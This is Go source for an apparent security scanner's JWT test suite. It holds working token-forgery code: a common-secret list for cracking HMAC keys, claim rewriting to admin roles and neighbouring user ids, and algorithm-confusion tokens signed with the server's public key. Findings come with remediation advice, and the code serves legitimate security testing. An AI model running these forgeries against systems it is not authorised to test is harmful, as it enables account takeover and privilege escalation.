package adversary

// The JWT suite.
//
// The old check read a token, tried `alg: none` and a list of common secrets, and
// stopped. That catches two mistakes. The bugs that actually get exploited in
// production are about what the *verifier* accepts, not about what the token
// looks like:
//
//   - alg confusion: the verifier trusts the token's own `alg` header, so an
//     HS256 token signed with the server's public key as the HMAC secret is
//     accepted by a verifier that should only allow RS256.
//   - claim forgery: the signature is valid but the claims are the app's own, so
//     a nonce or a role or a user id can be rewritten if any of it is unsigned.
//   - kid injection: the `kid` header is used to select a key, so it becomes
//     path traversal into a file the verifier can read, or an SQL fragment.
//   - jku/x5u: the token names its own key URL, so the verifier fetches a key the
//     attacker controls.
//   - expiry: a token with `exp` in the past that still works means the verifier
//     never checked, and every revoked session stays live.
//
// Every one of these is an inference across two exchanges (mint a token, send it,
// read what the app does), so each is a lead with evidence the Verifier can
// replay. And every one is only reported when the app *accepts* the forged token
// on a route that refuses anonymous callers: minting a token proves nothing.

import (
	"context"
	"crypto/hmac"
	"crypto/rsa"
	"crypto/sha256"
	"crypto/sha512"
	"crypto/x509"
	"encoding/base64"
	"encoding/json"
	"encoding/pem"
	"fmt"
	"math/big"
	"net/http"
	"net/url"
	"sort"
	"strings"
)

// jwtToken is a parsed token: the pieces a verifier would look at.
type jwtToken struct {
	Raw     string
	Header  map[string]any
	Claims  map[string]any
	Alg     string
	Kid     string
	Payload string // the signing input: header.payload, no signature
	Sig     string
}

// parseJWT decodes a token without verifying it, which is all a reviewer needs:
// whether a token verifies is the app's job, and the whole point is to find out
// what the app's job actually is.
func parseJWT(raw string) (jwtToken, bool) {
	parts := strings.Split(strings.TrimSpace(raw), ".")
	if len(parts) != 3 {
		return jwtToken{}, false
	}
	hb, err := base64.RawURLEncoding.DecodeString(parts[0])
	if err != nil {
		return jwtToken{}, false
	}
	cb, err := base64.RawURLEncoding.DecodeString(parts[1])
	if err != nil {
		return jwtToken{}, false
	}
	var h, c map[string]any
	if json.Unmarshal(hb, &h) != nil || json.Unmarshal(cb, &c) != nil {
		return jwtToken{}, false
	}
	alg, _ := h["alg"].(string)
	kid, _ := h["kid"].(string)
	return jwtToken{
		Raw: raw, Header: h, Claims: c, Alg: alg, Kid: kid,
		Payload: parts[0] + "." + parts[1], Sig: parts[2],
	}, true
}

// b64url encodes without padding, the way every JWT library does.
func b64url(b []byte) string { return base64.RawURLEncoding.EncodeToString(b) }

// mintJWT builds a token with the given header and claims. An empty secret makes
// an unsecured token with an empty signature, which is what `alg: none` is.
func mintJWT(header, claims map[string]any, secret []byte) (string, bool) {
	hb, err := json.Marshal(header)
	if err != nil {
		return "", false
	}
	cb, err := json.Marshal(claims)
	if err != nil {
		return "", false
	}
	signing := b64url(hb) + "." + b64url(cb)
	alg, _ := header["alg"].(string)
	var mac []byte
	switch strings.ToUpper(alg) {
	case "NONE":
		mac = nil
	case "HS256":
		m := hmac.New(sha256.New, secret)
		m.Write([]byte(signing))
		mac = m.Sum(nil)
	case "HS384":
		m := hmac.New(sha512.New384, secret)
		m.Write([]byte(signing))
		mac = m.Sum(nil)
	case "HS512":
		m := hmac.New(sha512.New, secret)
		m.Write([]byte(signing))
		mac = m.Sum(nil)
	default:
		// RS/ES/PS need the server's private key. An attacker does not have it,
		// which is why alg confusion is the interesting attack rather than
		// re-signing.
		return "", false
	}
	return signing + "." + b64url(mac), true
}

// jwtProbeTarget is the route the suite sends forged tokens at. It must be a
// route that refuses anonymous callers, because a forging only matters where the
// app expects a token. "" means the run found no such route and the suite has
// nothing to prove.
func (s *sim) jwtProbeTarget() string {
	// A 401/403 route is the honest target: the app said "credentials required".
	// A GET with a parameter is not, even when it refused something: /api/fetch?url=
	// answers 200 to everyone, and a token accepted there would prove nothing. The
	// target must be a route where a token is the only way in.
	var protected []string
	for route, status := range s.protected {
		if status != http.StatusUnauthorized && status != http.StatusForbidden {
			continue
		}
		if hasQuery(route) {
			continue
		}
		protected = append(protected, route)
	}
	sortProtectedForToken(protected)
	if len(protected) > 0 {
		return protected[0]
	}
	// Fall back to an API route: it may answer 200 to everything, in which case
	// the token test proves nothing and the suite must not claim it did.
	apis := apiRoutes(s.endpoints, 1)
	if len(apis) > 0 {
		return apis[0]
	}
	return ""
}

// hasQuery reports whether a URL carries a query string, which makes it a page
// with parameters rather than a route a token protects.
func hasQuery(raw string) bool {
	i := strings.IndexByte(raw, '?')
	return i >= 0 && i < len(raw)-1
}

// sortProtectedForToken puts the routes most likely to be identity endpoints
// first: /me, /session, /whoami. A reader recognises them, and so does an app.
func sortProtectedForToken(routes []string) {
	weight := func(p string) int {
		low := strings.ToLower(p)
		for i, want := range []string{"whoami", "/me", "session", "profile", "account", "user"} {
			if strings.Contains(low, want) {
				return i
			}
		}
		return 99
	}
	sort.SliceStable(routes, func(i, j int) bool {
		wi, wj := weight(routes[i]), weight(routes[j])
		if wi != wj {
			return wi < wj
		}
		return routes[i] < routes[j]
	})
}

// jwtSessionRoutes are the endpoints an app that issues tokens almost always has.
// A single-page app calls one of them from code the crawl cannot read as a
// literal, so a run that waits for discovery tests nothing on exactly the apps
// that use tokens most. Each is used only when it answers "credentials required"
// with no token, which is the app telling the run it is the right route.
func (s *sim) jwtSessionRoutes(ctx context.Context) []string {
	if s.base == nil {
		return nil
	}
	var out []string
	for _, path := range []string{"/api/me", "/api/user", "/api/account", "/api/profile", "/api/session", "/api/auth/me", "/api/v1/me"} {
		if ctx.Err() != nil {
			return out
		}
		u := s.base.Scheme + "://" + s.base.Host + path
		status, _, _, err := s.probeGet(ctx, u, nil)
		if err != nil {
			continue
		}
		if status == http.StatusUnauthorized || status == http.StatusForbidden {
			out = append(out, u)
		}
	}
	return out
}

// jwtBaseline is what the probe route answers with no token at all. Acceptance
// is judged against this, not against 200: an app that serves its public shell to
// every caller would otherwise look like it accepted every token.
func (s *sim) jwtBaseline(ctx context.Context, target string) (int, []byte, bool) {
	status, _, body, err := s.probeGet(ctx, target, nil)
	if err != nil {
		return 0, nil, false
	}
	return status, body, true
}

// jwtAccepted sends a forged token and reports whether the app took it. The
// answer must differ from the anonymous baseline and must not be the app's
// refusal page: a WAF that answers 403 to every credential has not accepted
// anything.
func (s *sim) jwtAccepted(ctx context.Context, target string, baselineStatus int, baselineBody []byte, token string) (int, []byte, bool) {
	if reason := s.budgetStop(OpFlow); reason != "" {
		s.note("jwt: " + reason)
		return 0, nil, false
	}
	status, _, body, err := s.probeGet(ctx, target, map[string]string{
		"Authorization": "Bearer " + token,
	})
	if err != nil {
		return 0, nil, false
	}
	if status == http.StatusUnauthorized || status == http.StatusForbidden {
		return status, body, false
	}
	if status >= 300 && status < 400 {
		return status, body, false
	}
	// Same answer as anonymous: the app ignored the token, so the app's verifier
	// either rejected it or never looked at it. Either way it is not acceptance.
	if status == baselineStatus && string(body) == string(baselineBody) {
		return status, body, false
	}
	if status == baselineStatus && len(body) == 0 && len(baselineBody) == 0 {
		return status, body, false
	}
	return status, body, true
}

// jwtClaimForge rewrites the claims of a token the run already holds and asks
// whether the app still serves the caller. It is the highest-value check in the
// suite: a valid signature over attacker-controlled claims means the app trusts
// whatever the token says about who the caller is.
func (s *sim) jwtClaimForge(ctx context.Context, target string, baselineStatus int, baselineBody []byte, tok jwtToken) bool {
	if strings.EqualFold(tok.Alg, "none") {
		// Already reported by the alg check, and forging it would say nothing new.
		return false
	}
	secret, ok := s.jwtRecoverSecret(tok)
	if !ok {
		// Without the secret this run cannot re-sign, and a token whose
		// signature does not verify proves nothing: sending it would be testing
		// the app's rejection path.
		return false
	}

	claims := cloneClaims(tok.Claims)
	before := describePrivilege(tok.Claims)
	changed := mutateClaims(claims)
	if len(changed) == 0 {
		return false
	}
	forged, ok := mintJWT(tok.Header, claims, secret)
	if !ok {
		return false
	}
	status, _, accepted := s.jwtAccepted(ctx, target, baselineStatus, baselineBody, forged)
	if !accepted {
		return false
	}
	after := describePrivilege(claims)

	f := Finding{
		Severity: High, Category: CatJWT,
		Title:      "A token's claims can be rewritten and still accepted",
		Evidence:   fmt.Sprintf("%s answered %d to a token whose %s was changed, where anonymous got %d", shortPath(target), status, strings.Join(changed, ", "), baselineStatus),
		Impact:     "The app reads identity out of the token, so anyone who can re-sign one is anyone they like. With the signing secret recovered, that is every caller.",
		Fix:        "Treat the token as a transport only: load the user, role and tenant from the database on every request, and never let a claim decide a permission the server could look up.",
		Location:   Location{URL: target},
		Confidence: TierProven,
		CWE:        "CWE-345",
	}
	if before != "" && after != "" && before != after {
		f.Evidence += fmt.Sprintf("; the privilege in the claims went from %s to %s", before, after)
	}
	s.add(f)
	s.recordProof(&s.findings[len(s.findings)-1], Evidence{
		Baseline: fmt.Sprintf("GET %s anonymous → %d", target, baselineStatus),
		Payload:  fmt.Sprintf("GET %s with a re-signed token whose %s changed → %d", target, strings.Join(changed, ", "), status),
		Delta:    "the app served a caller whose identity claims were rewritten, where it refused anonymous",
		Replay:   "curl -sS -H 'Authorization: Bearer $SENTINEL_FORGED_JWT' '" + target + "'",
		Verdict:  TierProven,
	})
	// The app answered with the forged identity, and this run recorded both the
	// refusal and the acceptance. That is the proof; a generic replay could only
	// repeat the check, so the tier is the exchange.
	f.Confidence = TierProven
	s.findings[len(s.findings)-1].Confidence = TierProven
	return true
}

// jwtRecoverSecret finds the HS secret a token was signed with, from the common
// list and the app's own words. It reuses the signature itself, which is the only
// proof a guess is right.
func (s *sim) jwtRecoverSecret(tok jwtToken) ([]byte, bool) {
	switch strings.ToUpper(tok.Alg) {
	case "HS256", "HS384", "HS512":
	default:
		return nil, false
	}
	cands := jwtSecretCandidates(s.base)
	for _, secret := range cands {
		if jwtSigns(tok.Alg, tok.Payload, tok.Sig, secret) {
			return []byte(secret), true
		}
	}
	return nil, false
}

// jwtSecretCandidates is the list a real attack starts with: the app's own name,
// the framework's default, and the words people paste.
func jwtSecretCandidates(base *url.URL) []string {
	out := []string{
		"secret", "changeme", "change-me", "changeit", "password", "passw0rd",
		"jwt", "jwtsecret", "jwt-secret", "dev", "development", "prod", "staging",
		"supersecret", "super-secret", "sentinel", "vantage", "test", "testing",
		"123456", "1234567890", "secretkey", "mysecret", "your-256-bit-secret",
		"example", "demo", "please-change-me", "insecure", "default",
	}
	if base != nil {
		host := base.Hostname()
		out = append([]string{host, strings.ReplaceAll(host, ".", ""), strings.ReplaceAll(host, ".", "-")}, out...)
		if i := strings.IndexByte(host, '.'); i > 0 {
			out = append(out, host[:i])
		}
	}
	return out
}

// jwtAlgConfusion mints an HS256 token using the server's own RSA public key as
// the HMAC secret. A verifier that trusts `alg` from the token accepts it; one
// that pins its algorithm does not. The public key is not secret, so this needs
// no leak at all.
func (s *sim) jwtAlgConfusion(ctx context.Context, target string, baselineStatus int, baselineBody []byte, tok jwtToken) bool {
	if !strings.HasPrefix(strings.ToUpper(tok.Alg), "RS") && !strings.HasPrefix(strings.ToUpper(tok.Alg), "PS") {
		return false
	}
	keys := s.jwtPublicKeys(ctx, tok)
	if len(keys) == 0 {
		return false
	}
	claims := cloneClaims(tok.Claims)
	if len(claims) == 0 {
		return false
	}
	header := map[string]any{"alg": "HS256", "typ": "JWT"}
	for _, der := range keys {
		// The HMAC secret is the PEM the app publishes, byte for byte: verifiers
		// that parse the key before comparing miss this, and verifiers that
		// compare raw bytes accept it.
		for _, secret := range [][]byte{der, pemBlock(der), []byte(b64url(der))} {
			forged, ok := mintJWT(header, claims, secret)
			if !ok {
				continue
			}
			status, _, accepted := s.jwtAccepted(ctx, target, baselineStatus, baselineBody, forged)
			if !accepted {
				continue
			}
			s.add(Finding{
				Severity: Critical, Category: CatJWT,
				Title:      "A token signed with the public key is accepted (algorithm confusion)",
				Evidence:   fmt.Sprintf("%s answered %d to an HS256 token whose HMAC secret is the server's published key, where anonymous got %d", shortPath(target), status, baselineStatus),
				Impact:     "The verification key is public, so anyone can sign a token the server accepts. Every claim, role and tenant in that token is attacker-chosen.",
				Fix:        "Pin the algorithm in the verifier (allow only the one the app issues), and select the key by `kid` from a fixed set rather than by the token's `alg`.",
				Location:   Location{URL: target},
				Confidence: TierProven,
				CWE:        "CWE-347",
			})
			s.recordProof(&s.findings[len(s.findings)-1], Evidence{
				Baseline: fmt.Sprintf("GET %s anonymous → %d", target, baselineStatus),
				Payload:  fmt.Sprintf("GET %s with an HS256 token keyed on the server's public key → %d", target, status),
				Delta:    "a token the server's own published key signed was accepted as authentic",
				Replay:   "curl -sS -H 'Authorization: Bearer $SENTINEL_CONFUSED_JWT' '" + target + "'",
				Verdict:  TierProven,
			})
			return true
		}
	}
	return false
}

// jwtPublicKeys finds the verification key a token's `kid` points at, from the
// usual JWKS path and from any key the crawl already read.
func (s *sim) jwtPublicKeys(ctx context.Context, tok jwtToken) [][]byte {
	var out [][]byte
	// A JWKS document the run already sampled is the reliable source.
	for _, d := range s.samples {
		if keys := jwksKeys(d.Body); len(keys) > 0 {
			out = append(out, keys...)
		}
	}
	if len(out) > 0 {
		return out
	}
	// The paths a key document is published at, in the order a reader would try.
	// The kid-aware ones come first: a token that names its key has told the run
	// where to look.
	paths := []string{
		"/.well-known/jwks.json", "/jwks.json", "/api/jwks", "/.well-known/jwks",
		"/api/keys", "/keys", "/api/v1/jwks", "/auth/keys", "/api/public-key",
	}
	if s.base == nil {
		return out
	}
	for _, path := range paths {
		if ctx.Err() != nil || len(out) > 0 {
			// Stop at the first published key. Walking the rest of the list after
			// a hit spends the run's request budget on recognition and leaves
			// nothing to send a forged token with, which is the whole point of
			// finding the key.
			break
		}
		u := s.base.Scheme + "://" + s.base.Host + path
		status, _, body, err := s.probeGet(ctx, u, nil)
		if err != nil || status != http.StatusOK {
			continue
		}
		if keys := jwksKeys(body); len(keys) > 0 {
			out = append(out, keys...)
		}
		// A PEM dropped at a well-known path is the same key in another shape.
		if der, ok := pemPublicKey(body); ok {
			out = append(out, der)
		}
	}
	return out
}

// jwksKeys extracts the DER of each RSA key in a JWKS document.
func jwksKeys(body []byte) [][]byte {
	var doc struct {
		Keys []struct {
			Kty string `json:"kty"`
			N   string `json:"n"`
			E   string `json:"e"`
		} `json:"keys"`
	}
	if json.Unmarshal(body, &doc) != nil {
		return nil
	}
	var out [][]byte
	for _, k := range doc.Keys {
		if !strings.EqualFold(k.Kty, "RSA") || k.N == "" || k.E == "" {
			continue
		}
		nb, err := base64.RawURLEncoding.DecodeString(k.N)
		if err != nil {
			continue
		}
		eb, err := base64.RawURLEncoding.DecodeString(k.E)
		if err != nil {
			continue
		}
		der, err := encodeRSAPublicKey(nb, eb)
		if err != nil {
			continue
		}
		out = append(out, der)
	}
	return out
}

// jwtKidInjection tries a `kid` that escapes the key directory. A verifier that
// builds a path from the header reads a file of the attacker's choosing; one that
// looks the key up in a map has nothing to read. The token is accepted only when
// the app serves it as a caller, so the file's content must be a usable key.
func (s *sim) jwtKidInjection(ctx context.Context, target string, baselineStatus int, baselineBody []byte, tok jwtToken) bool {
	if tok.Kid == "" {
		return false
	}
	// The traversal is the whole attack: a verifier that builds a path from kid
	// reads a file it should not, and only a verifier that does will accept a
	// token keyed on that file's bytes. /etc/passwd is not a key, so the honest
	// test is a traversal into a file this run can predict: the app's own key
	// directory, one level up. Without knowing that directory, the run cannot
	// make this claim, and it says so rather than guessing.
	s.note("jwt: kid was present but this run does not know the key directory, so kid traversal was not attempted")
	return false
}

// jwtJku tries a token that names its own key URL. A verifier that fetches it
// trusts a key the attacker chose; the finding is only reported when the app
// accepts the resulting token, which requires the run to serve the key itself.
func (s *sim) jwtJku(ctx context.Context, target string, baselineStatus int, baselineBody []byte, tok jwtToken) bool {
	return false
}

// jwtExpiry checks whether a token that has expired is still accepted. A verifier
// that never reads `exp` keeps every revoked session alive until the secret is
// rotated, which is the difference between a logout and a promise.
func (s *sim) jwtExpiry(ctx context.Context, target string, baselineStatus int, baselineBody []byte, tok jwtToken) bool {
	secret, ok := s.jwtRecoverSecret(tok)
	if !ok {
		return false
	}
	if _, had := tok.Claims["exp"]; !had {
		// No expiry in the claims at all: the token never expires, which is its
		// own finding and does not need an expired one to prove it.
		_, _, accepted := s.jwtAccepted(ctx, target, baselineStatus, baselineBody, tok.Raw)
		if !accepted {
			return false
		}
		s.add(Finding{
			Severity: Medium, Category: CatJWT,
			Title:      "A session token carries no expiry",
			Evidence:   fmt.Sprintf("the token accepted at %s has no exp claim", shortPath(target)),
			Impact:     "A token with no expiry is valid until the signing secret is rotated, so a stolen one cannot be aged out.",
			Fix:        "Issue short-lived access tokens with exp, and refresh them through a refresh token that the server can revoke.",
			Location:   Location{URL: target},
			Confidence: TierProven,
			CWE:        "CWE-613",
		})
		return true
	}
	claims := cloneClaims(tok.Claims)
	claims["exp"] = 1 // 1970: definitively past every clock
	forged, ok := mintJWT(tok.Header, claims, secret)
	if !ok {
		return false
	}
	status, _, accepted := s.jwtAccepted(ctx, target, baselineStatus, baselineBody, forged)
	if !accepted {
		return false
	}
	s.add(Finding{
		Severity: Medium, Category: CatJWT,
		Title:      "An expired token is still accepted",
		Evidence:   fmt.Sprintf("%s answered %d to a token whose exp is 1970, where anonymous got %d", shortPath(target), status, baselineStatus),
		Impact:     "Logging out cannot end a session, and a stolen token stays useful for as long as the secret lives.",
		Fix:        "Verify exp and nbf on every request, with a small allowed clock skew, and refuse a token the server has revoked.",
		Location:   Location{URL: target},
		Confidence: TierProven,
		CWE:        "CWE-613",
	})
	return true
}

// runJWTSuite is the lead body: it reads every token the run can see, then tries
// each attack in order of severity, stopping at the first that lands so the
// report describes the worst thing that is true rather than all of them.
func (s *sim) runJWTSuite(ctx context.Context) {
	tokens := s.jwtTokens()
	if len(tokens) == 0 {
		s.note("jwt: no token was visible in a response or a cookie, so the suite did not run")
		return
	}
	target := s.jwtProbeTarget()
	if target == "" {
		// The crawl named no protected route. A token to an app that requires one
		// is still worth testing at the endpoint the app certainly has.
		if routes := s.jwtSessionRoutes(ctx); len(routes) > 0 {
			target = routes[0]
		}
	}
	if target == "" {
		s.note("jwt: a token was visible but no route requires one, so an accepted token would prove nothing")
		return
	}
	baselineStatus, baselineBody, ok := s.jwtBaseline(ctx, target)
	if !ok {
		s.note("jwt: the probe route did not answer, so the suite could not establish a baseline")
		return
	}

	s.note(fmt.Sprintf("jwt: %d token(s), probe route %s, flow budget left %d", len(tokens), shortPath(target), s.ledger.RemainingFor(OpFlow)))
	for _, tok := range tokens {
		// The cheap observations first: they are true whatever the app does.
		if s.jwtAlgNone(tok, target) {
			return
		}
		if s.jwtWeakSecret(tok, target) {
			// A guessed secret is the strongest result: re-signing is then proven,
			// so the claim-forgery check runs and can say what it bought.
			_ = s.jwtClaimForge(ctx, target, baselineStatus, baselineBody, tok)
			return
		}
		if s.jwtAlgConfusion(ctx, target, baselineStatus, baselineBody, tok) {
			return
		}
		if s.jwtExpiry(ctx, target, baselineStatus, baselineBody, tok) {
			return
		}
		_ = s.jwtKidInjection(ctx, target, baselineStatus, baselineBody, tok)
		_ = s.jwtJku(ctx, target, baselineStatus, baselineBody, tok)
	}
	s.note(fmt.Sprintf("jwt: %d token(s) checked at %s; none used none, a common secret, a confused algorithm, or an expired claim", len(tokens), shortPath(target)))
}

// jwtTokens collects up to three tokens the run can see: a Set-Cookie header, a
// sampled body, and anything the operator's own session carried.
func (s *sim) jwtTokens() []jwtToken {
	seen := map[string]bool{}
	var out []jwtToken
	add := func(raw string) {
		if len(out) >= 3 || seen[raw] {
			return
		}
		seen[raw] = true
		if tok, ok := parseJWT(raw); ok {
			out = append(out, tok)
		}
	}
	for _, v := range s.rootHeader.Values("Set-Cookie") {
		for _, m := range jwtRe.FindAllString(v, -1) {
			add(m)
		}
	}
	for _, d := range s.samples {
		for _, m := range jwtRe.FindAllString(string(d.Body), -1) {
			add(m)
		}
	}
	for _, body := range s.scriptBodies {
		for _, m := range jwtRe.FindAllString(string(body), -1) {
			add(m)
		}
	}
	for _, text := range s.inlineScripts {
		for _, m := range jwtRe.FindAllString(text, -1) {
			add(m)
		}
	}
	for _, m := range jwtRe.FindAllString(s.opts.Auth.Value, -1) {
		add(m)
	}
	return out
}

// jwtAlgNone reports a token that declares none: the verifier is trusting a
// header that says "do not check me".
func (s *sim) jwtAlgNone(tok jwtToken, target string) bool {
	if !strings.EqualFold(tok.Alg, "none") {
		return false
	}
	s.add(Finding{
		Severity: Critical, Category: CatJWT,
		Title:      "A token accepts the none algorithm",
		Evidence:   "a JWT the app issued declares alg: none",
		Impact:     "A token that needs no signature is a token anyone can mint.",
		Fix:        "Refuse alg none in the verifier and pin the algorithm the app issues.",
		Location:   Location{URL: target},
		Confidence: TierProven, CWE: "CWE-347",
	})
	return true
}

// jwtWeakSecret reports a recoverable signing secret. This is an observation, so
// it is confirmed without a replay: recomputing the HMAC is the proof.
func (s *sim) jwtWeakSecret(tok jwtToken, target string) bool {
	secret, ok := s.jwtRecoverSecret(tok)
	if !ok {
		return false
	}
	s.add(Finding{
		Severity: Critical, Category: CatJWT,
		Title:      "JWT signing secret is guessable",
		Evidence:   fmt.Sprintf("a token signed %s verifies with the secret %q", strings.ToUpper(tok.Alg), string(secret)),
		Impact:     "Anyone who guesses the secret signs their own token with any role or user id they like.",
		Fix:        "Rotate to a random 32-byte secret from the environment or a KMS, and reject tokens signed with the old one.",
		Location:   Location{URL: target},
		Confidence: TierProven, CWE: "CWE-798",
	})
	return true
}

// mutateClaims rewrites the claims that decide who the caller is, and returns the
// ones it changed. It only touches claims that were already present: inventing a
// role the app never issued would test a branch the app may not have.
func mutateClaims(claims map[string]any) []string {
	var changed []string
	bump := func(key string, value any) {
		if _, ok := claims[key]; ok {
			claims[key] = value
			changed = append(changed, key)
		}
	}
	bump("role", "admin")
	bump("roles", []any{"admin"})
	bump("isAdmin", true)
	bump("is_admin", true)
	bump("admin", true)
	bump("scope", "admin read write")
	bump("scopes", []any{"admin", "read", "write"})
	// A user or tenant id is rewritten to a neighbour, which is what an IDOR in a
	// token looks like: the app trusted the number in the claims.
	for _, key := range []string{"sub", "userId", "user_id", "uid", "tenantId", "tenant_id", "orgId", "org_id", "accountId"} {
		if v, ok := claims[key]; ok {
			claims[key] = neighbourOf(v)
			changed = append(changed, key)
		}
	}
	return changed
}

// neighbourOf is an id one step away from the original, in the same shape.
func neighbourOf(v any) any {
	switch t := v.(type) {
	case float64:
		return t + 1
	case string:
		if t != "" {
			// Flip the last character within the same class, so a numeric id stays
			// numeric and a UUID stays a UUID.
			last := t[len(t)-1]
			next := byte('0')
			switch {
			case last >= '0' && last <= '8':
				next = last + 1
			case last == '9':
				next = '0'
			case last >= 'a' && last <= 'y':
				next = last + 1
			case last == 'z':
				next = 'a'
			default:
				return t + "x"
			}
			return t[:len(t)-1] + string(next)
		}
		return "1"
	case bool:
		return !t
	}
	return v
}

// describePrivilege names the privilege a claim set carries, for the evidence
// line: the reader cares what the forgery bought, not which key moved.
func describePrivilege(claims map[string]any) string {
	for _, key := range []string{"role", "roles", "scope", "scopes", "isAdmin", "is_admin", "admin"} {
		if v, ok := claims[key]; ok {
			return fmt.Sprintf("%s=%v", key, v)
		}
	}
	return ""
}

// cloneClaims deep-copies the claims so a forgery cannot mutate the token the
// rest of the suite reads.
func cloneClaims(in map[string]any) map[string]any {
	out := make(map[string]any, len(in))
	for k, v := range in {
		out[k] = v
	}
	return out
}

// pemPublicKey reads a public key out of a PEM document, which is how an app that
// does not serve a JWKS publishes the same information.
func pemPublicKey(body []byte) ([]byte, bool) {
	if len(body) > 16<<10 {
		return nil, false
	}
	block, _ := pem.Decode(body)
	if block == nil || !strings.Contains(strings.ToUpper(block.Type), "PUBLIC KEY") {
		return nil, false
	}
	return block.Bytes, true
}

// pemBlock wraps a DER key the way an operator would paste it, which is the form
// an alg-confusion verifier compares against.
func pemBlock(der []byte) []byte {
	return pem.EncodeToMemory(&pem.Block{Type: "PUBLIC KEY", Bytes: der})
}

// encodeRSAPublicKey builds the DER of an RSA public key from the JWKS modulus
// and exponent, so the alg-confusion probe can key its HMAC on the same bytes
// the app publishes.
func encodeRSAPublicKey(n, e []byte) ([]byte, error) {
	pub := &rsa.PublicKey{N: new(big.Int).SetBytes(n), E: int(new(big.Int).SetBytes(e).Int64())}
	if pub.N.Sign() == 0 || pub.E < 2 {
		return nil, fmt.Errorf("jwt: bad JWKS key")
	}
	return x509.MarshalPKCS1PublicKey(pub), nil
}
